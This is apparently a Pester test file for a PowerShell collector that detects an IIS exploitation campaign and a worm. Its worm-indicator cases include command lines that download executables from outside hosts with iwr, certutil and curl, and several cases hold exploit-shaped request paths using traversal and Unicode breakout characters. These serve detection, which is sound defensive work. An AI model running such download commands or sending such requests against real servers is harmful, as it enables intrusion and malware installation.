# Pattern tests. The regexes and functions are loaded from the collector with the PowerShell AST,
# so the tests exercise exactly what ships. If a case disagrees with the documented expected behaviour, stop and report it to the maintainer;
# do not change the expectation to make it pass.
# Pester 5. Plain ASCII, LF.

BeforeAll {
    . (Join-Path $PSScriptRoot 'Common.ps1')
    $p = Get-ScriptAst $script:CollectorPath
    $script:RxArtexNum = Get-VariableAssignmentValue $p.Ast 'rxArtexNum'
    $script:RxArtexName = Get-VariableAssignmentValue $p.Ast 'rxArtexName'
    $script:RxMarker = Get-VariableAssignmentValue $p.Ast 'rxMarker'
    # v1.17: request rules used by Get-RequestRule (HTTPERR), loaded under the names the collector uses.
    foreach ($n in @('rxBreakout', 'rxCarrier', 'rxHuntressPath', 'rxExchCert', 'rxReadback', 'rxCookieless', 'rxTravRaw', 'rxTravDec')) {
        Set-Variable -Scope Script -Name $n -Value (Get-VariableAssignmentValue $p.Ast $n)
    }
    # v2.1: worm patterns and helpers.
    foreach ($n in @('rxWormIndicator', 'rxWormLoaderName', 'rxWormTaskName', 'rxDefenderRelevant')) {
        Set-Variable -Scope Script -Name $n -Value (Get-VariableAssignmentValue $p.Ast $n)
    }
    foreach ($fn in @('Get-SystemWebFixedBuild', 'Get-CompiledRecordRule', 'Test-DefenderLogFileOnly', 'Get-RequestRule', 'Get-CompileLanguage',
            'Get-WormLoaderTier', 'Get-WormExclusionTier', 'Get-ExclusionChangeItem', 'Test-PublicAddress', 'Get-OutboundWebFanout',
            'Merge-ConfigTable', 'Get-FindingKey')) {
        . ([scriptblock]::Create((Get-FunctionDefinitionText $p.Ast $fn)))
    }
    function U([int]$code) { return [string][char]$code }
    # Define Get-DecodedCommand from its own source text, in this scope only.
    . ([scriptblock]::Create((Get-FunctionDefinitionText $p.Ast 'Get-DecodedCommand')))

    function Get-ArtexResult([string]$cmd) {
        # Mirrors Classify4688: raw command line plus decoded text; the number marker is checked before the name.
        $decoded = Get-DecodedCommand $cmd
        $all = if ($decoded) { "$cmd $decoded" } else { $cmd }
        if ($all -match $script:RxArtexNum) { return 'PROC-ARTEX-MARKER' }
        if ($all -match $script:RxArtexName) { return 'PROC-ARTEX-NAME' }
        return 'None'
    }
}

Describe 'ARTEX command-line markers (v1.16)' {
    It '<Cmd> -> <Expected>' -TestCases @(
        @{ Cmd = 'cmd /c echo artex-7421'; Expected = 'PROC-ARTEX-MARKER' }
        @{ Cmd = 'cmd /c echo ARTEX_12'; Expected = 'PROC-ARTEX-MARKER' }
        @{ Cmd = 'cmd.exe /c echo artex 3 & whoami'; Expected = 'PROC-ARTEX-MARKER' }
        @{ Cmd = 'cmd /c echo artex:44'; Expected = 'PROC-ARTEX-MARKER' }
        @{ Cmd = 'powershell -c "Write-Output artex"'; Expected = 'PROC-ARTEX-NAME' }
        @{ Cmd = 'C:\tools\cartex.exe /run 5'; Expected = 'None' }
        @{ Cmd = 'cmd /c echo artexample 7'; Expected = 'None' }
        @{ Cmd = 'net user ClearTextPassword'; Expected = 'None' }
        @{ Cmd = 'powershell -enc YwBtAGQAIAAvAGMAIABlAGMAaABvACAAYQByAHQAZQB4AC0ANwA0ADIAMQA='; Expected = 'PROC-ARTEX-MARKER' }
    ) {
        param($Cmd, $Expected)
        Get-ArtexResult $Cmd | Should -BeExactly $Expected
    }
}

Describe 'Get-DecodedCommand' {
    It 'decodes -enc to the original command' {
        Get-DecodedCommand 'powershell -enc YwBtAGQAIAAvAGMAIABlAGMAaABvACAAYQByAHQAZQB4AC0ANwA0ADIAMQA=' | Should -BeExactly 'cmd /c echo artex-7421'
    }
    It 'accepts abbreviation <Switch>' -TestCases @(
        @{ Switch = '-e' }, @{ Switch = '-ec' }, @{ Switch = '-en' }, @{ Switch = '-enc' }, @{ Switch = '-EncodedCommand' }, @{ Switch = '/enc' }
    ) {
        param($Switch)
        Get-DecodedCommand "powershell.exe $Switch YwBtAGQAIAAvAGMAIABlAGMAaABvACAAYQByAHQAZQB4AC0ANwA0ADIAMQA=" | Should -BeExactly 'cmd /c echo artex-7421'
    }
    It 'returns nothing for a switch that is not an EncodedCommand abbreviation' {
        Get-DecodedCommand 'powershell.exe -ExecutionPolicy YwBtAGQAIAAvAGMAIABlAGMAaABvACAAYQByAHQAZQB4AC0ANwA0ADIAMQA=' | Should -BeExactly ''
    }
    It 'returns nothing for a short command line' { Get-DecodedCommand 'cmd /c dir' | Should -BeExactly '' }
}

Describe 'NemesIIS request marker (rxMarker)' {
    It '<Text> -> <Match>' -TestCases @(
        @{ Text = 'GET /x NMS:0a1b2c3d4e'; Match = $true }
        @{ Text = 'X-NemesIIS: 1'; Match = $true }
        @{ Text = '__NEM_payload'; Match = $true }
        @{ Text = 'GET /owa/ NMS:zz'; Match = $false }
        @{ Text = 'GET /owa/auth/logon.aspx'; Match = $false }
    ) {
        param($Text, $Match)
        ($Text -match $script:RxMarker) | Should -Be $Match
    }
}

Describe 'Breakout characters (rxBreakout, v1.17 adds U+2029 and U+FF02)' {
    It '<Name> -> <Match>' -TestCases @(
        @{ Name = 'U+201C raw'; Code = 0x201C; Text = ''; Match = $true }
        @{ Name = 'U+201D raw'; Code = 0x201D; Text = ''; Match = $true }
        @{ Name = 'U+2028 raw'; Code = 0x2028; Text = ''; Match = $true }
        @{ Name = 'U+2029 raw'; Code = 0x2029; Text = ''; Match = $true }
        @{ Name = 'U+FF02 raw'; Code = 0xFF02; Text = ''; Match = $true }
        @{ Name = 'U+2029 UTF-8'; Code = 0; Text = '/a%E2%80%A9b'; Match = $true }
        @{ Name = 'U+FF02 UTF-8 lower case'; Code = 0; Text = '/a%ef%bc%82b'; Match = $true }
        @{ Name = 'U+2029 %u'; Code = 0; Text = '/a%u2029b'; Match = $true }
        @{ Name = 'U+FF02 %u'; Code = 0; Text = '/a%uFF02b'; Match = $true }
        @{ Name = 'U+202A (not a breakout)'; Code = 0; Text = '/a%E2%80%AAb'; Match = $false }
        @{ Name = 'ASCII quote'; Code = 0; Text = '/a"b'; Match = $false }
    ) {
        param($Name, $Code, $Text, $Match)
        $t = if ($Code) { '/a' + (U $Code) + 'b' } else { $Text }
        ($t -match $script:rxBreakout) | Should -Be $Match -Because $Name
    }
}

Describe 'System.Web.dll fixed build (Get-SystemWebFixedBuild, v1.17)' {
    # Values from the December 8 2026 .NET updates; every patched server in the v1.16 fleet run (Dec 15 2026) had exactly
    # 4.8.4813.0 (.NET 4.8) or 4.8.9366.0 (.NET 4.8.1); the unpatched Server 2012 R2 Essentials server had 4.8.4676.0.
    It '<File> -> fixed from <Fixed>, fixed now <IsFixed>' -TestCases @(
        @{ File = '4.8.9366.0'; Fixed = '4.8.9366.0'; IsFixed = $true }
        @{ File = '4.8.9400.0'; Fixed = '4.8.9366.0'; IsFixed = $true }
        @{ File = '4.8.9300.0'; Fixed = '4.8.9366.0'; IsFixed = $false }
        @{ File = '4.8.4813.0'; Fixed = '4.8.4813.0'; IsFixed = $true }
        @{ File = '4.8.4676.0'; Fixed = '4.8.4813.0'; IsFixed = $false }
    ) {
        param($File, $Fixed, $IsFixed)
        $fb = Get-SystemWebFixedBuild ([version]$File)
        [string]$fb | Should -BeExactly $Fixed
        ([version]$File -ge $fb) | Should -Be $IsFixed
    }
    It 'returns nothing for a branch without a mapped build (<File>)' -TestCases @(@{ File = '4.7.4152.0' }, @{ File = '4.6.1590.0' }, @{ File = '2.0.50727.9000' }) {
        param($File)
        Get-SystemWebFixedBuild ([version]$File) | Should -BeNullOrEmpty
    }
}

Describe 'ASP.NET build records (Get-CompiledRecordRule, v1.17)' {
    BeforeAll {
        $script:Rec = '<?xml version="1.0" encoding="utf-8"?><preserve resultType="3" virtualPath="VP" hash="1" assembly="App_Web_x" type="ASP.default_aspx"><filedeps><filedep name="VP" /></filedeps></preserve>'
    }
    It 'an ordinary page is not flagged' { Get-CompiledRecordRule ($script:Rec.Replace('VP', '/default.aspx')) | Should -BeNullOrEmpty }
    It 'U+2028 in the virtual path is Strong' { (Get-CompiledRecordRule ($script:Rec.Replace('VP', '/a' + (U 0x2028) + 'b.aspx'))).Rule | Should -BeExactly 'FILE-ASPNET-COMPILED-EXPLOIT-PATH' }
    It 'U+2029 as an XML character reference is Strong' { (Get-CompiledRecordRule ($script:Rec.Replace('VP', '/a&#x2029;b.aspx'))).Tier | Should -BeExactly 'Strong' }
    It 'U+FF02 as a decimal reference is Strong' { (Get-CompiledRecordRule ($script:Rec.Replace('VP', '/a&#65282;b.aspx'))).Tier | Should -BeExactly 'Strong' }
    It 'the WinSxS aspnet_webadmin carrier alone is Suspicious' {
        $r = Get-CompiledRecordRule ($script:Rec.Replace('VP', '/WinSxS/amd64_aspnet_webadmin_b03f5f7f11d50a3a/default.aspx'))
        $r.Rule | Should -BeExactly 'FILE-ASPNET-COMPILED-CARRIER-PATH'; $r.Tier | Should -BeExactly 'Suspicious'
    }
}

Describe 'Defender detections on log files (Test-DefenderLogFileOnly, v1.17)' {
    It '<Path> -> <Expected>' -TestCases @(
        @{ Path = 'file:_\\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy3\Apache24\logs\access.log; file:_C:\Apache24\logs\error.log'; Expected = $true }
        @{ Path = 'file:_C:\logs\A.LOG'; Expected = $true }
        @{ Path = 'file:_F:\u1\webplus2017\curl.exe'; Expected = $false }
        @{ Path = 'file:_C:\a\access.log; file:_C:\a\x.exe'; Expected = $false }
        @{ Path = ''; Expected = $false }
    ) {
        param($Path, $Expected)
        Test-DefenderLogFileOnly $Path | Should -Be $Expected
    }
}

Describe 'HTTPERR request rules (Get-RequestRule, v1.17)' {
    It '<Uri> -> <Rule>' -TestCases @(
        @{ Uri = '/owa/x?NMS:0a1b2c3d4e'; Rule = 'IIS-REQ-NEMESIIS-MARKER' }
        @{ Uri = '/a/(x(abc))/default.aspx'; Rule = 'IIS-REQ-105519-SHAPE' }
        @{ Uri = '/.../.../WinSxS/x/aspnet_webadmin%EF%BC%82x'; Rule = 'IIS-REQ-NEMESIIS-SHAPE' }
        @{ Uri = '/%2e%2e/WebResource.axd?d=1'; Rule = 'IIS-REQ-105519-TRAVERSAL-AXD' }
        @{ Uri = '/owa/auth/logon.aspx'; Rule = '' }
    ) {
        param($Uri, $Rule)
        $dec = [Uri]::UnescapeDataString($Uri)
        Get-RequestRule $Uri $dec | Should -BeExactly $Rule
    }
}

Describe 'Compilation language (Get-CompileLanguage, v1.17, information only)' {
    It 'reads defaultLanguage from the compilation element' { Get-CompileLanguage '<configuration><system.web><compilation debug="false" defaultLanguage="c#"/></system.web></configuration>' | Should -BeExactly 'c#' }
    It 'ignores a commented-out compilation element' { Get-CompileLanguage '<system.web><!-- <compilation defaultLanguage="vb"/> --><compilation debug="false"/></system.web>' | Should -BeExactly '' }
}

Describe 'NemesIIS Autohunt worm checks (v2.1)' {
    It 'worm indicator: <Text> -> <Expected>' -TestCases @(
        @{ Text = 'powershell -c "iwr http://i.jiancai008.com/sys/iis.exe -OutFile C:\Windows\Temp\iis.exe"'; Expected = $true }
        @{ Text = 'certutil -urlcache -f http://x.trustx.cc/sys/iis.exe a.exe'; Expected = $true }
        @{ Text = 'curl http://i.zhzy999.net/sys/sihosts.exe'; Expected = $true }
        @{ Text = 'POST /iispost.php'; Expected = $true }
        @{ Text = 'User-Agent: autohunt/1.0'; Expected = $true }
        @{ Text = 'http://i.vietnam852.com:88/'; Expected = $true }
        @{ Text = 'C:\Windows\System32\inetsrv\iisreset.exe /noforce'; Expected = $false }
        @{ Text = 'autohunter.exe'; Expected = $false }
        @{ Text = 'Get-Website | Select-Object name'; Expected = $false }
    ) {
        param($Text, $Expected)
        ($Text -match $script:rxWormIndicator) | Should -Be $Expected
    }
    It 'loader tier: <Path> -> "<Expected>"' -TestCases @(
        @{ Path = 'C:\Windows\Temp\iis.exe'; Expected = 'Suspicious' }
        @{ Path = 'C:\inetpub\wwwroot\iisadmin.exe'; Expected = 'Suspicious' }
        @{ Path = 'C:\ProgramData\x\iisadmin.exe.exe'; Expected = 'Suspicious' }
        @{ Path = 'C:\Users\Public\dll.exe'; Expected = 'Suspicious' }
        @{ Path = 'C:\ProgramData\dllhost.exe'; Expected = 'Suspicious' }
        @{ Path = 'C:\Windows\System32\dllhost.exe'; Expected = '' }
        @{ Path = 'C:\WINDOWS\SysWOW64\dllhost.exe'; Expected = '' }
        @{ Path = '"C:\Windows\system32\dllhost.exe"'; Expected = '' }
        @{ Path = 'dllhost.exe'; Expected = '' }
        @{ Path = 'C:\Windows\System32\inetsrv\iisreset.exe'; Expected = '' }
        @{ Path = 'C:\Windows\System32\inetsrv\w3wp.exe'; Expected = '' }
        @{ Path = ''; Expected = '' }
    ) {
        param($Path, $Expected)
        Get-WormLoaderTier $Path | Should -BeExactly $Expected
    }
    It 'exclusion tier: <Value> -> "<Expected>"' -TestCases @(
        @{ Value = 'iis.exe'; Expected = 'Strong' }
        @{ Value = 'C:\ProgramData\Microsoft\iisadmin.exe'; Expected = 'Strong' }
        @{ Value = 'dll.exe'; Expected = 'Strong' }
        @{ Value = 'C:\Users\Public\dllhost.exe'; Expected = 'Strong' }
        @{ Value = 'dllhost.exe'; Expected = 'Suspicious' }
        @{ Value = 'C:\Windows\System32\dllhost.exe'; Expected = 'Suspicious' }
        @{ Value = 'C:\Program Files\Microsoft\Exchange Server\V15'; Expected = '' }
        @{ Value = 'w3wp.exe'; Expected = '' }
        @{ Value = 'C:\Windows\Microsoft.NET\Framework64\v4.0.30319\Temporary ASP.NET Files'; Expected = '' }
    ) {
        param($Value, $Expected)
        Get-WormExclusionTier $Value | Should -BeExactly $Expected
    }
    It 'task name <Name> -> <Expected>' -TestCases @(
        @{ Name = 'WinDefUpd'; Expected = $true }, @{ Name = 'WinDefUpdBoot'; Expected = $true }, @{ Name = 'windefupd'; Expected = $true }
        @{ Name = 'Windows Defender Scheduled Scan'; Expected = $false }, @{ Name = 'WinDefUpdate'; Expected = $false }
    ) {
        param($Name, $Expected)
        ($Name -match $script:rxWormTaskName) | Should -Be $Expected
    }
    It 'Defender name <Name> is Strong: <Expected>' -TestCases @(
        @{ Name = 'Name: Worm:Win32/IISNemes.A'; Expected = $true }
        @{ Name = 'Name: Trojan:Win64/Convagent.DA!MTB'; Expected = $true }
        @{ Name = 'Name: Trojan:Win64/Convagent.DB!MTB'; Expected = $true }
        @{ Name = 'Name: Trojan:Win32/Wacatac.B!ml'; Expected = $false }
        @{ Name = 'Name: Trojan:Win64/Convagent.DAB'; Expected = $false }
    ) {
        param($Name, $Expected)
        ($Name -match $script:rxDefenderRelevant) | Should -Be $Expected
    }
    It 'reads the excluded items from a 5007 message' {
        $m = "Microsoft Defender Antivirus Configuration has changed. If this is an unexpected event you should review the settings as this may be the result of malware.`r`n`tOld value: `r`n`tNew value: HKLM\SOFTWARE\Microsoft\Windows Defender\Exclusions\Processes\iis.exe = 0x0"
        @(Get-ExclusionChangeItem $m) | Should -Be @('iis.exe')
        $m2 = "New value: HKLM\SOFTWARE\Microsoft\Windows Defender\Exclusions\Paths\C:\ProgramData\x = 0x0"
        @(Get-ExclusionChangeItem $m2) | Should -Be @('C:\ProgramData\x')
    }
    It 'public address <A> -> <Expected>' -TestCases @(
        @{ A = '8.8.8.8'; Expected = $true }, @{ A = '2606:4700::1111'; Expected = $true }, @{ A = '10.1.2.3'; Expected = $false }
        @{ A = '172.20.0.1'; Expected = $false }, @{ A = '192.168.5.242'; Expected = $false }, @{ A = '127.0.0.1'; Expected = $false }
        @{ A = '169.254.1.1'; Expected = $false }, @{ A = '100.64.0.1'; Expected = $false }, @{ A = '::1'; Expected = $false }
        @{ A = 'fe80::1'; Expected = $false }, @{ A = 'fd00::1'; Expected = $false }, @{ A = '0.0.0.0'; Expected = $false }, @{ A = '::ffff:10.0.0.1'; Expected = $false }
    ) {
        param($A, $Expected)
        Test-PublicAddress $A | Should -Be $Expected
    }
    It 'counts distinct public addresses per process on ports 80 and 443 only' {
        $c = [System.Collections.Generic.List[object]]::new()
        foreach ($i in 1..120) { $c.Add([pscustomobject]@{ RemoteAddress = "45.33.$([int]($i / 200)).$($i % 200 + 1)"; RemotePort = 80; State = 'SynSent'; OwningProcess = 4242 }) }
        foreach ($i in 1..30) { $c.Add([pscustomobject]@{ RemoteAddress = "52.1.1.$i"; RemotePort = 443; State = 'Established'; OwningProcess = 777 }) }
        $c.Add([pscustomobject]@{ RemoteAddress = '52.1.1.1'; RemotePort = 443; State = 'Established'; OwningProcess = 777 })
        $c.Add([pscustomobject]@{ RemoteAddress = '10.0.0.5'; RemotePort = 443; State = 'Established'; OwningProcess = 777 })
        $c.Add([pscustomobject]@{ RemoteAddress = '52.9.9.9'; RemotePort = 8443; State = 'Established'; OwningProcess = 777 })
        $c.Add([pscustomobject]@{ RemoteAddress = '52.9.9.8'; RemotePort = 443; State = 'TimeWait'; OwningProcess = 777 })
        $r = @(Get-OutboundWebFanout $c 100)
        $r.Count | Should -Be 2
        $r[0].Pid | Should -Be 4242; $r[0].Addresses | Should -Be 120; $r[0].Scanning | Should -BeTrue
        $r[1].Pid | Should -Be 777; $r[1].Addresses | Should -Be 30; $r[1].Scanning | Should -BeFalse
    }
}

Describe 'Run modes and the reported-indicator state (v2.2)' {
    It 'Merge-ConfigTable lays mode settings over the general ones, table by table' {
        $base = @{ Adapter = 'Syncro'; Syncro = @{ EmailMode = 'Applicable'; UploadMode = 'Applicable'; NotifyEmail = 'a@example.com' } }
        $over = @{ Syncro = @{ EmailMode = 'AlertsOnly'; UploadMode = 'AlertsOnly' } }
        $m = Merge-ConfigTable $base $over
        $m.Adapter | Should -Be 'Syncro'
        $m.Syncro.EmailMode | Should -Be 'AlertsOnly'
        $m.Syncro.UploadMode | Should -Be 'AlertsOnly'
        $m.Syncro.NotifyEmail | Should -Be 'a@example.com'
        $base.Syncro.EmailMode | Should -Be 'Applicable' -Because 'the general settings are not changed'
    }
    It 'Merge-ConfigTable accepts a missing mode table' {
        $m = Merge-ConfigTable @{ EvidenceMode = 'Auto' } @{}
        $m.EvidenceMode | Should -Be 'Auto'
    }
    It 'An event-time finding keeps its time in the key' {
        $f = [pscustomobject]@{ Tier = 'Strong'; Rule = 'DEFENDER-DETECTION-RELEVANT'; Source = 'BuiltIn:Defender'; TimeUtc = '2026-12-10T20:20:31.000Z'; Detail = 'HackTool:Win32/Malgent!MTB F:\u1\curl.exe' }
        $k = Get-FindingKey $f '2026-12-18T01:00:00.000Z'
        $k | Should -Match '2026-12-10T20:20:31'
        Get-FindingKey $f '2026-12-19T01:00:00.000Z' | Should -Be $k -Because 'the same event on the next day is not new'
    }
    It 'A point-in-time finding is the same on the next run even with a new process id' {
        $a = [pscustomobject]@{ Tier = 'Strong'; Rule = 'PROC-LIVE-WORM-LOADER'; Source = 'BuiltIn:Processes'; TimeUtc = '2026-12-18T01:00:00.000Z'; Detail = 'Running: PID 4120 C:\x\iis.exe parent w3wp (2212)' }
        $b = [pscustomobject]@{ Tier = 'Strong'; Rule = 'PROC-LIVE-WORM-LOADER'; Source = 'BuiltIn:Processes'; TimeUtc = '2026-12-19T01:00:00.000Z'; Detail = 'Running: PID 880 C:\x\iis.exe parent w3wp (3016)' }
        Get-FindingKey $a '2026-12-18T01:00:00.000Z' | Should -Be (Get-FindingKey $b '2026-12-19T01:00:00.000Z')
    }
    It 'A different file is a different indicator' {
        $a = [pscustomobject]@{ Tier = 'Strong'; Rule = 'FILE-WORM-LOADER-NAME'; Source = 'BuiltIn:Filesystem'; TimeUtc = '2026-12-15T02:00:00.000Z'; Detail = 'C:\inetpub\iis.exe' }
        $b = [pscustomobject]@{ Tier = 'Strong'; Rule = 'FILE-WORM-LOADER-NAME'; Source = 'BuiltIn:Filesystem'; TimeUtc = '2026-12-15T02:00:00.000Z'; Detail = 'C:\Windows\Temp\iis.exe' }
        Get-FindingKey $a 'x' | Should -Not -Be (Get-FindingKey $b 'x')
    }
}
